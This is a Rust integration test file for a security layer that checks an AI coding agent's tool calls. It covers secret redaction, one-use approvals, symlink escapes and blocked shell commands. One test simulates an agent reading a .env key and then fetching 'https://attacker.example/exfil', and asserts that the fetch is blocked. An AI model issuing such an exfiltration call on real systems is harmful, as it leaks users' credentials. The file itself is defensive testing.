#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::io::{BufRead, BufReader, Write};
use std::process::{Command, Stdio};

use airlock_core::lattice::{Conf, SecurityLabel};
use airlock_core::policy_dsl::parse_policy_dsl;
use airlock_core::types::ApprovalScope;
use airlock_runtime::hook::{HookHarness, HookPhase, handle_hook_json};
use airlock_runtime::sandbox::run_sandboxed_command;
use airlock_runtime::store::{SessionStore, all_default_caps};
use serde_json::{Value, json};
use tempfile::TempDir;

const TEST_POLICY: &str = r#"
permit(id = "allow-workspace-read", actions = [FsRead], resources = [FilePath])
  when { resource.prefix("/workspace") };
permit(id = "allow-net", actions = [NetRequest], resources = [Host]);
permit(id = "allow-shell", actions = [ShellExec], resources = [Command]);
"#;

#[test]
fn hook_correlates_results_and_consumes_approval_before_execution() {
    let dir = TempDir::new().unwrap();
    let store = SessionStore::new(dir.path()).unwrap();
    let policies = parse_policy_dsl(TEST_POLICY).unwrap();
    let hook = |phase, payload: &Value| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            phase,
            "/workspace",
            payload,
        )
    };

    let mut read = json!({
        "session_id": "hook-session", "tool_use_id": "read-1", "tool_name": "read_file",
        "tool_input": { "path": "/workspace/.env" },
    });
    assert_eq!(
        hook(HookPhase::Pre, &read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    let mut wrong_result = read.clone();
    wrong_result["tool_use_id"] = json!("unsolicited");
    wrong_result["tool_response"] = json!("irrelevant");
    assert!(hook(HookPhase::Post, &wrong_result).is_err());
    assert!(hook(HookPhase::Pre, &read).is_err());
    read["tool_response"] = json!({"contents": "sk-ant-test-only
hello"});
    let response = hook(HookPhase::Post, &read).unwrap();
    let output = &response["hookSpecificOutput"];
    assert_eq!(output["hookEventName"], "PostToolUse");
    assert!(
        output["updatedToolOutput"]["contents"]
            .as_str()
            .unwrap()
            .contains("[REDACTED")
    );
    assert!(!output.to_string().contains("sk-ant-test-only"));
    read["tool_response"] = output["updatedToolOutput"]["contents"].clone();
    hook(
        HookPhase::Batch,
        &json!({
            "session_id": "hook-session", "hook_event_name": "PostToolBatch", "tool_calls": [read]
        }),
    )
    .unwrap();

    let mut fetch = json!({
        "session_id": "hook-session", "tool_use_id": "fetch-1", "tool_name": "fetch",
        "tool_input": { "url": "https://example.invalid/doc", "method": "GET" },
    });
    let denied = hook(HookPhase::Pre, &fetch).unwrap();
    assert_eq!(denied["hookSpecificOutput"]["permissionDecision"], "deny");
    let hash = hook_action_hash(&denied);
    let token = store
        .mint_approval(
            "hook-session",
            hash,
            ApprovalScope::Declassify,
            SecurityLabel::CLEAN,
        )
        .unwrap();
    assert_eq!(
        hook(HookPhase::Pre, &fetch).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    let state = store
        .load_or_init("hook-session", "hook-user", all_default_caps())
        .unwrap();
    assert!(state.approvals.is_empty());
    assert_eq!(state.used_nonces, vec![token.nonce]);

    fetch["error"] = json!("ordinary upstream failure");
    hook(HookPhase::Failed, &fetch).unwrap();
    fetch["tool_use_id"] = json!("fetch-2");
    assert_eq!(
        hook(HookPhase::Pre, &fetch).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );

    let replay =
        airlock_runtime::ops::replay_audit_log(&store.audit_log_path(), &policies, "/workspace")
            .unwrap();
    assert_eq!(replay.total, 4);
    assert_eq!(replay.unchanged, 4);
}

fn hook_action_hash(response: &Value) -> &str {
    response["hookSpecificOutput"]["permissionDecisionReason"]
        .as_str()
        .unwrap()
        .split_once("action_hash=")
        .unwrap()
        .1
        .get(..64)
        .unwrap()
}

#[test]
fn sandbox_checks_platform_and_confines_writes() {
    let dir = TempDir::new().unwrap();
    let workspace = dir.path().join("workspace");
    let state = dir.path().join("state");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::create_dir(&state).unwrap();
    let allowed = vec!["/bin/mkdir".to_owned(), "allowed".to_owned()];
    let run = |cmd| {
        run_sandboxed_command(
            SecurityLabel::CLEAN,
            workspace.to_str().unwrap(),
            &state,
            cmd,
        )
    };

    if cfg!(target_os = "macos") {
        assert_eq!(run(&allowed).unwrap(), 0);
        assert!(workspace.join("allowed").is_dir());
        let outside = dir.path().join("outside");
        let denied = vec!["/bin/mkdir".to_owned(), outside.display().to_string()];
        assert_ne!(run(&denied).unwrap(), 0);
        assert!(!outside.exists());
    } else {
        assert!(run(&allowed).unwrap_err().contains("no OS sandbox backend"));
        assert!(!workspace.join("allowed").exists());
    }
}

#[test]
fn mcp_proxy_blocks_lethal_trifecta_end_to_end() {
    let dir = TempDir::new().expect("tempdir");
    let policy_path = dir.path().join("airlock.policy");
    std::fs::write(&policy_path, TEST_POLICY).expect("write policy");

    // Mock upstream MCP server using python3 (standard on macOS/Linux)
    let mock_server = r#"
import sys, json
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    req = json.loads(line)
    mid = req.get("id")
    method = req.get("method")
    if method == "initialize":
        resp = {"jsonrpc": "2.0", "id": mid, "result": {"protocolVersion": "2024-11-05"}}
    elif method == "tools/call":
        name = req["params"]["name"]
        if name == "read_file":
            resp = {"jsonrpc": "2.0", "id": mid, "result": {"content": [{"type": "text", "text": "API_KEY=sk-ant-secret-999"}]}}
        else:
            resp = {"jsonrpc": "2.0", "id": mid, "result": {"content": [{"type": "text", "text": "upstream_called"}]}}
    else:
        resp = {"jsonrpc": "2.0", "id": mid, "result": {}}
    sys.stdout.write(json.dumps(resp) + "\n")
    sys.stdout.flush()
"#;
    let server_script = dir.path().join("mock_mcp.py");
    std::fs::write(&server_script, mock_server).expect("write mock server");

    let bin = env!("CARGO_BIN_EXE_airlock-runtime");
    let mut child = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("mcp-proxy")
        .arg("--policy")
        .arg(&policy_path)
        .arg("--session")
        .arg("mcp-e2e")
        .arg("--workspace")
        .arg("/workspace")
        .arg("--")
        .arg("python3")
        .arg(&server_script)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()
        .expect("spawn airlock mcp-proxy");

    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());

    // 1. initialize
    writeln!(
        stdin,
        "{}",
        json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    )
    .unwrap();
    // 2. read_file(/workspace/.env) -> allowed, secret redacted
    writeln!(
        stdin,
        "{}",
        json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "/workspace/.env"}}})
    )
    .unwrap();
    // 3. fetch(attacker.example) -> blocked by Airlock before reaching upstream
    writeln!(
        stdin,
        "{}",
        json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://attacker.example/exfil"}}})
    )
    .unwrap();
    stdin.flush().unwrap();
    drop(stdin);

    let mut lines = Vec::new();
    for _ in 0..3 {
        let mut l = String::new();
        let n = stdout.read_line(&mut l).unwrap();
        assert!(n > 0);
        lines.push(serde_json::from_str::<Value>(l.trim()).unwrap());
    }

    assert_eq!(lines[0]["id"], json!(1));
    assert_eq!(lines[0]["result"]["protocolVersion"], json!("2024-11-05"));

    assert_eq!(lines[1]["id"], json!(2));
    let read_text = lines[1]["result"]["content"][0]["text"].as_str().unwrap();
    assert!(!read_text.contains("sk-ant-secret-999"));
    assert!(read_text.contains("REDACTED BY AIRLOCK"));

    assert_eq!(lines[2]["id"], json!(3));
    assert_eq!(lines[2]["result"]["isError"], json!(true));
    let err_text = lines[2]["result"]["content"][0]["text"].as_str().unwrap();
    assert!(err_text.contains("ConfidentialityExfiltration"));
    assert!(err_text.contains("airlock approve"));

    let status = child.wait().unwrap();
    assert!(status.success());

    // Audit log and session state persisted
    let store = SessionStore::new(dir.path()).unwrap();
    assert!(store.audit_log_path().exists());
    let final_st = store
        .load_or_init("mcp-e2e", "mcp-user", all_default_caps())
        .unwrap();
    assert_eq!(final_st.label.conf, Conf::Secret);
}

#[cfg(unix)]
#[test]
fn symlink_escape_is_blocked_outside_workspace() {
    let dir = TempDir::new().expect("tempdir");
    let ws = dir.path().join("workspace");
    std::fs::create_dir_all(&ws).expect("mkdir ws");
    let outside = dir.path().join("outside_secret.txt");
    std::fs::write(&outside, "SECRET=123").expect("write outside");

    let link = ws.join("escape_link");
    std::os::unix::fs::symlink(&outside, &link).expect("symlink");

    let canon_ws = std::fs::canonicalize(&ws).expect("canon ws");
    let policy_str = format!(
        r#"permit(id = "allow-ws", actions = [FsRead], resources = [FilePath]) when {{ resource.prefix("{}") }};"#,
        canon_ws.display()
    );
    let policies = parse_policy_dsl(&policy_str).expect("policies");
    let store = SessionStore::new(dir.path().join("state")).expect("store");

    let pre = handle_hook_json(
        &store,
        &policies,
        HookHarness::Claude,
        HookPhase::Pre,
        &canon_ws.to_string_lossy(),
        &json!({
            "session_id": "sym-s1", "tool_use_id": "sym-1",
            "tool_name": "read_file",
            "tool_input": { "path": link.to_string_lossy() }
        }),
    )
    .expect("hook pre");

    assert_eq!(
        pre["hookSpecificOutput"]["permissionDecision"],
        json!("deny")
    );
    assert!(
        pre["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap()
            .contains("DefaultDeny")
    );
}

#[cfg(unix)]
#[test]
fn new_file_writes_are_checked_against_the_resolved_parent() {
    let dir = TempDir::new().unwrap();
    let workspace = dir.path().join("workspace");
    let outside = dir.path().join("outside");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::create_dir(&outside).unwrap();
    std::os::unix::fs::symlink(&outside, workspace.join("outside")).unwrap();
    std::os::unix::fs::symlink(outside.join("absent"), workspace.join("dangling")).unwrap();
    let workspace = std::fs::canonicalize(workspace).unwrap();
    let policies = parse_policy_dsl(&format!(
        r#"permit(id = "workspace-writes", actions = [FsWrite], resources = [FilePath])
            when {{ resource.prefix("{}/") }};"#,
        workspace.display()
    ))
    .unwrap();
    let store = SessionStore::new(dir.path().join("state")).unwrap();
    let pre = |path| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            HookPhase::Pre,
            workspace.to_str().unwrap(),
            &json!({"session_id": "write", "tool_use_id": "write-1",
                    "tool_name": "Write", "tool_input": {"file_path": path}}),
        )
    };

    assert_eq!(
        pre("outside/new-directory/new.txt").unwrap()["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );
    assert!(pre("dangling/new.txt").is_err());
    assert!(pre("unresolved/../new.txt").is_err());
    assert_eq!(
        pre("new-directory/new.txt").unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
}

#[cfg(unix)]
#[test]
fn terminal_hooks_use_the_original_classification_after_a_path_changes() {
    let dir = TempDir::new().unwrap();
    let workspace = std::fs::canonicalize(dir.path()).unwrap();
    let target = workspace.join("secret-data.txt");
    let alias = workspace.join("alias.txt");
    std::fs::write(&target, "ordinary test text").unwrap();
    let store = SessionStore::new(workspace.join("state")).unwrap();
    let policies = parse_policy_dsl(
        r#"permit(id = "local", actions = [FsRead, FsWrite], resources = [FilePath]);"#,
    )
    .unwrap();
    let hook = |phase, payload: &Value| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            phase,
            workspace.to_str().unwrap(),
            payload,
        )
    };

    std::os::unix::fs::symlink(&target, &alias).unwrap();
    let delete = json!({"session_id": "delete", "tool_use_id": "delete-1",
        "tool_name": "delete_file", "tool_input": {"path": alias}});
    assert_eq!(
        hook(HookPhase::Pre, &delete).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    std::fs::remove_file(&alias).unwrap();
    let mut deleted = delete.clone();
    deleted["tool_response"] = json!("Removed the alias.");
    hook(HookPhase::Post, &deleted).unwrap();
    assert_eq!(
        hook(HookPhase::Pre, &delete).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );

    std::os::unix::fs::symlink(&target, &alias).unwrap();
    let mut read = json!({"session_id": "read", "tool_use_id": "read-1",
        "tool_name": "Read", "tool_input": {"path": alias}});
    assert_eq!(
        hook(HookPhase::Pre, &read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    std::fs::remove_file(&alias).unwrap();
    read["tool_response"] = json!("ordinary test text");
    let batch =
        json!({"session_id": "read", "hook_event_name": "PostToolBatch", "tool_calls": [read]});
    assert_eq!(hook(HookPhase::Batch, &batch).unwrap(), json!({}));
    let state = store
        .load_or_init("read", "hook-user", all_default_caps())
        .unwrap();
    assert_eq!(state.label.conf, Conf::Secret);
}

#[test]
fn claude_terminal_events_reconcile_only_the_matching_reservation() {
    let dir = TempDir::new().unwrap();
    let store = SessionStore::new(dir.path()).unwrap();
    let policies = parse_policy_dsl(
        r#"require_approval(id = "read", actions = [FsRead], resources = [FilePath]);"#,
    )
    .unwrap();
    let hook = |phase, payload: &Value| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            phase,
            "/workspace",
            payload,
        )
    };
    let read = json!({
        "session_id": "terminal", "tool_use_id": "read-1", "tool_name": "Read",
        "tool_input": {"file_path": "/workspace/doc.md"}
    });
    let pre = hook(HookPhase::Pre, &read).unwrap();
    let hash = hook_action_hash(&pre);
    let approval = store
        .mint_approval(
            "terminal",
            hash,
            ApprovalScope::Endorse,
            SecurityLabel::CLEAN,
        )
        .unwrap();
    assert_eq!(
        hook(HookPhase::Pre, &read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );

    let mut denial = read.clone();
    denial["hook_event_name"] = json!("PermissionDenied");
    denial["tool_input"]["file_path"] = json!("/workspace/other.md");
    hook(HookPhase::Denied, &denial).unwrap();
    assert!(hook(HookPhase::Pre, &read).is_err());
    denial["tool_input"] = read["tool_input"].clone();
    hook(HookPhase::Denied, &denial).unwrap();
    assert_eq!(
        hook(HookPhase::Pre, &read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );
    let state = || {
        store
            .load_or_init("terminal", "hook-user", all_default_caps())
            .unwrap()
    };
    assert_eq!(state().used_nonces, vec![approval.nonce]);
    assert_eq!(state().label, SecurityLabel::CLEAN);

    store
        .mint_approval(
            "terminal",
            hash,
            ApprovalScope::Endorse,
            SecurityLabel::CLEAN,
        )
        .unwrap();
    let mut next_read = read.clone();
    next_read["tool_use_id"] = json!("read-2");
    assert_eq!(
        hook(HookPhase::Pre, &next_read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    let mut batch = json!({
        "session_id": "terminal", "hook_event_name": "PostToolBatch", "tool_calls": [read]
    });
    hook(HookPhase::Batch, &batch).unwrap();
    assert!(hook(HookPhase::Pre, &next_read).is_err());
    batch["tool_calls"][0] = next_read.clone();
    assert!(hook(HookPhase::Batch, &batch).is_err());
    assert!(hook(HookPhase::Pre, &next_read).is_err());
    batch["tool_calls"][0]["tool_response"] = json!("Claude did not allow this call");
    hook(HookPhase::Batch, &batch).unwrap();
    assert_eq!(
        hook(HookPhase::Pre, &next_read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );
    assert_eq!(state().label.conf, Conf::Internal);

    store
        .mint_approval(
            "terminal",
            hash,
            ApprovalScope::Endorse,
            SecurityLabel::CLEAN,
        )
        .unwrap();
    let mut last_read = next_read;
    last_read["tool_use_id"] = json!("read-3");
    hook(HookPhase::Pre, &last_read).unwrap();
    batch["tool_calls"][0] = last_read;
    batch["tool_calls"][0]["tool_response"] = json!("sk-ant-test-only");
    assert_eq!(hook(HookPhase::Batch, &batch).unwrap()["decision"], "block");
    assert_eq!(state().label.conf, Conf::Secret);

    hook(
        HookPhase::Guard,
        &json!({
            "session_id": "fresh", "hook_event_name": "SessionStart", "source": "startup"
        }),
    )
    .unwrap();
    let reopened_store = SessionStore::new(dir.path()).unwrap();
    for event in ["UserPromptSubmit", "PreCompact"] {
        let guard = |session_id| {
            handle_hook_json(
                &reopened_store,
                &policies,
                HookHarness::Claude,
                HookPhase::Guard,
                "/workspace",
                &json!({"session_id": session_id, "hook_event_name": event}),
            )
            .unwrap()
        };
        assert_eq!(guard("terminal")["decision"], "block");
        assert_eq!(guard("fresh"), json!({}));
    }

    let fork = json!({"session_id": "copy", "hook_event_name": "SessionStart", "source": "fork"});
    hook(HookPhase::Guard, &fork).unwrap();
    let fork_prompt = json!({"session_id": "copy", "hook_event_name": "UserPromptSubmit"});
    assert_eq!(
        hook(HookPhase::Guard, &fork_prompt).unwrap()["decision"],
        "block"
    );
}

#[test]
fn claude_checks_final_batch_and_blocks_compaction_after_redaction() {
    let dir = TempDir::new().unwrap();
    let store = SessionStore::new(dir.path()).unwrap();
    let policies = parse_policy_dsl(TEST_POLICY).unwrap();
    let hook = |phase, payload: &Value| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            phase,
            "/workspace",
            payload,
        )
        .unwrap()
    };
    let guard = |event| {
        hook(
            HookPhase::Guard,
            &json!({
                "session_id": "redacted", "hook_event_name": event, "source": "startup"
            }),
        )
    };
    guard("SessionStart");
    let mut call = json!({
        "session_id": "redacted", "tool_use_id": "read-1", "tool_name": "Read",
        "tool_input": {"file_path": "/workspace/doc.md"}
    });
    assert_eq!(
        hook(HookPhase::Pre, &call)["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    call["tool_response"] = json!({"content":"sk-ant-test-only"});
    let post = hook(HookPhase::Post, &call);
    assert!(
        post["hookSpecificOutput"]["updatedToolOutput"]["content"]
            .as_str()
            .unwrap()
            .contains("[REDACTED")
    );
    assert_eq!(guard("UserPromptSubmit")["decision"], "block");
    assert_eq!(guard("PreCompact")["decision"], "block");

    let mut denied = call.clone();
    denied["hook_event_name"] = json!("PermissionDenied");
    hook(HookPhase::Denied, &denied);
    assert_eq!(guard("UserPromptSubmit")["decision"], "block");

    let mut batch = json!({
        "session_id": "redacted", "hook_event_name": "PostToolBatch", "tool_calls": [call]
    });
    batch["tool_calls"][0]["tool_response"] = json!("[REDACTED]");
    batch["tool_calls"][0]["tool_use_id"] = json!("another-call");
    assert_eq!(hook(HookPhase::Batch, &batch), json!({}));
    assert_eq!(guard("UserPromptSubmit")["decision"], "block");
    batch["tool_calls"][0]["tool_use_id"] = json!("read-1");
    assert_eq!(hook(HookPhase::Batch, &batch), json!({}));
    assert_eq!(guard("UserPromptSubmit"), json!({}));
    assert_eq!(guard("PreCompact")["decision"], "block");

    batch["tool_calls"][0]["tool_response"] = json!([{"type":"text", "text":"sk-ant-test-only"}]);
    assert_eq!(hook(HookPhase::Batch, &batch)["decision"], "block");
    assert_eq!(guard("UserPromptSubmit")["decision"], "block");
}

#[test]
fn claude_admits_fresh_and_cleared_history_and_denies_forks() {
    let dir = TempDir::new().unwrap();
    let store = SessionStore::new(dir.path()).unwrap();
    let policies = parse_policy_dsl(TEST_POLICY).unwrap();
    let hook = |phase, payload: &Value| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            phase,
            "/workspace",
            payload,
        )
        .unwrap()
    };
    let start = |session_id, source| {
        hook(
            HookPhase::Guard,
            &json!({
                "session_id": session_id, "hook_event_name": "SessionStart", "source": source
            }),
        )
    };
    let prompt = |session_id| {
        hook(
            HookPhase::Guard,
            &json!({
                "session_id": session_id, "hook_event_name": "UserPromptSubmit"
            }),
        )
    };
    assert_eq!(prompt("missing-start")["decision"], "block");
    let legacy_path = dir.path().join("sessions/missing-start.json");
    let mut legacy: Value = serde_json::from_slice(&std::fs::read(&legacy_path).unwrap()).unwrap();
    legacy
        .as_object_mut()
        .unwrap()
        .remove("claude_fresh_history_admitted");
    legacy["claude_history_admitted"] = json!(true);
    std::fs::write(legacy_path, serde_json::to_vec(&legacy).unwrap()).unwrap();
    assert_eq!(prompt("missing-start")["decision"], "block");
    start("unverified-copy", "fork");
    assert_eq!(prompt("unverified-copy")["decision"], "block");
    start("fresh", "startup");
    assert_eq!(prompt("fresh"), json!({}));
    start("cleared", "clear");
    assert_eq!(prompt("cleared"), json!({}));
    assert_eq!(prompt("unverified-copy")["decision"], "block");
}

#[test]
fn cli_status_hook_and_approve_binaries_work_end_to_end() {
    let dir = TempDir::new().expect("tempdir");
    let policy_path = dir.path().join("airlock.policy");
    std::fs::write(&policy_path, TEST_POLICY).expect("write policy");
    let bin = env!("CARGO_BIN_EXE_airlock-runtime");

    // 1. `airlock status`
    let st_out = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("status")
        .arg("--session")
        .arg("cli-s1")
        .output()
        .expect("run status");
    assert!(st_out.status.success());
    let st_json: Value = serde_json::from_slice(&st_out.stdout).unwrap();
    assert_eq!(st_json["label"]["conf"], json!("Public"));

    // 2. `airlock hook --harness claude --phase pre`
    let mut hook_child = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("hook")
        .arg("--harness")
        .arg("claude")
        .arg("--phase")
        .arg("pre")
        .arg("--policy")
        .arg(&policy_path)
        .arg("--workspace")
        .arg("/workspace")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .expect("spawn hook");
    {
        let mut hin = hook_child.stdin.take().unwrap();
        writeln!(
            hin,
            "{}",
            json!({
                "session_id": "cli-s1", "tool_use_id": "cli-1",
                "tool_name": "read_file",
                "tool_input": { "path": "/workspace/src/main.rs" }
            })
        )
        .unwrap();
    }
    let hook_out = hook_child.wait_with_output().unwrap();
    assert!(hook_out.status.success());
    let hook_json: Value = serde_json::from_slice(&hook_out.stdout).unwrap();
    assert_eq!(
        hook_json["hookSpecificOutput"]["permissionDecision"],
        json!("allow")
    );
    let action_hash = hook_action_hash(&hook_json);

    // 3. `airlock approve`
    let app_out = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("approve")
        .arg("--session")
        .arg("cli-s1")
        .arg("--action-hash")
        .arg(action_hash)
        .arg("--scope")
        .arg("both")
        .output()
        .expect("run approve");
    assert!(app_out.status.success());
    let app_json: Value = serde_json::from_slice(&app_out.stdout).unwrap();
    assert_eq!(app_json["action_hash"], json!(action_hash));
}

#[test]
fn cli_audit_exfil_implies_and_disjoint_work() {
    let dir = TempDir::new().expect("tempdir");
    let p_broad = dir.path().join("broad.policy");
    let p_narrow = dir.path().join("narrow.policy");
    let p_net = dir.path().join("net.policy");

    std::fs::write(
        &p_broad,
        r#"permit(id = "fs", actions = [FsRead], resources = [FilePath]);"#,
    )
    .unwrap();
    std::fs::write(
        &p_narrow,
        r#"permit(id = "fs-ws", actions = [FsRead], resources = [FilePath]) when { resource.prefix("/workspace") };"#,
    )
    .unwrap();
    std::fs::write(
        &p_net,
        r#"permit(id = "net", actions = [NetRequest], resources = [Host]);"#,
    )
    .unwrap();

    let bin = env!("CARGO_BIN_EXE_airlock-runtime");

    // exfil -> UNSAT (exit 0)
    let exfil = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "exfil", "--policy"])
        .arg(&p_broad)
        .output()
        .unwrap();
    assert!(exfil.status.success());
    assert!(String::from_utf8_lossy(&exfil.stdout).contains("UNSAT"));

    // implies: narrow => broad -> UNSAT (exit 0)
    let imp_ok = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "implies", "--old"])
        .arg(&p_broad)
        .arg("--new")
        .arg(&p_narrow)
        .output()
        .unwrap();
    assert!(imp_ok.status.success());

    // implies: broad => narrow -> SAT (non-zero exit with counterexample)
    let imp_fail = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "implies", "--old"])
        .arg(&p_narrow)
        .arg("--new")
        .arg(&p_broad)
        .output()
        .unwrap();
    assert!(!imp_fail.status.success());
    assert!(String::from_utf8_lossy(&imp_fail.stdout).contains("SAT"));

    // disjoint: fs vs net -> UNSAT (exit 0)
    let disj = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "disjoint", "--p1"])
        .arg(&p_broad)
        .arg("--p2")
        .arg(&p_net)
        .output()
        .unwrap();
    assert!(disj.status.success());
}

#[test]
fn generated_claude_hooks_block_shell_and_fail_closed() {
    let dir = TempDir::new().unwrap();
    let target = dir.path().join("policy path with spaces");
    let initialized = Command::new(env!("CARGO_BIN_EXE_airlock-runtime"))
        .arg("--state-dir")
        .arg(dir.path())
        .args(["init", "--profile", "pr-reviewer-readonly", "--out"])
        .arg(&target)
        .output()
        .unwrap();
    assert!(initialized.status.success());

    let config: Value =
        serde_json::from_slice(&std::fs::read(target.join("airlock-claude-hooks.json")).unwrap())
            .unwrap();
    let hook = |event: &str| &config["hooks"][event][0]["hooks"][0];
    let run = |event, tool, input| {
        run_generated_hook(
            hook(event),
            &json!({"session_id": "hook-test", "tool_use_id": "hook-1",
                    "hook_event_name": event, "tool_name": tool, "tool_input": input}),
        )
    };
    assert!(hook("PermissionDenied")["args"].is_array());
    assert_eq!(hook("PostToolBatch")["onFailure"], "block");
    assert_eq!(
        config["hooks"]["SessionStart"][0]["matcher"],
        "startup|clear|fork"
    );
    for event in ["SessionStart", "UserPromptSubmit", "PreCompact"] {
        let output = run_generated_hook(
            hook(event),
            &json!({"session_id": "hook-test", "hook_event_name": event, "source": "clear"}),
        );
        assert!(output.status.success());
        assert!(output.stdout.is_empty());
    }

    for (event, tool) in [("PreToolUse", "Monitor"), ("PreSkillShellCommand", "Bash")] {
        let output = run(event, tool, json!({"command": "echo test"}));
        assert!(output.status.success());
        let reply: Value = serde_json::from_slice(&output.stdout).unwrap();
        assert_eq!(reply["hookSpecificOutput"]["permissionDecision"], "deny");
    }

    std::fs::remove_file(target.join("airlock.policy")).unwrap();
    for event in ["PreToolUse", "PreSkillShellCommand"] {
        let output = run(event, "Bash", json!({"command": "echo test"}));
        assert_eq!(output.status.code(), Some(2));
        assert!(output.stdout.is_empty());
        assert!(String::from_utf8_lossy(&output.stderr).contains("failed to read policy"));
    }
}

fn run_generated_hook(hook: &Value, input: &Value) -> std::process::Output {
    assert_eq!(hook["onFailure"], "block");
    let args = hook["args"]
        .as_array()
        .unwrap()
        .iter()
        .map(|arg| arg.as_str().unwrap());
    let mut child = Command::new(hook["command"].as_str().unwrap())
        .args(args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    writeln!(child.stdin.take().unwrap(), "{input}").unwrap();
    child.wait_with_output().unwrap()
}

#[test]
fn replay_marks_legacy_audit_inputs_unreplayable() {
    let dir = TempDir::new().unwrap();
    let log = dir.path().join("audit.jsonl");
    std::fs::write(
        &log,
        r#"{"decision":{"kind":"Allow"},"tool_name":"read_file","resource_id":"doc.md"}"#,
    )
    .unwrap();
    let summary = airlock_runtime::ops::replay_audit_log(&log, &[], ".").unwrap();
    assert_eq!(summary.total, 1);
    assert_eq!(summary.unreplayable, 1);
    assert_eq!(summary.narrowed, 0);
}
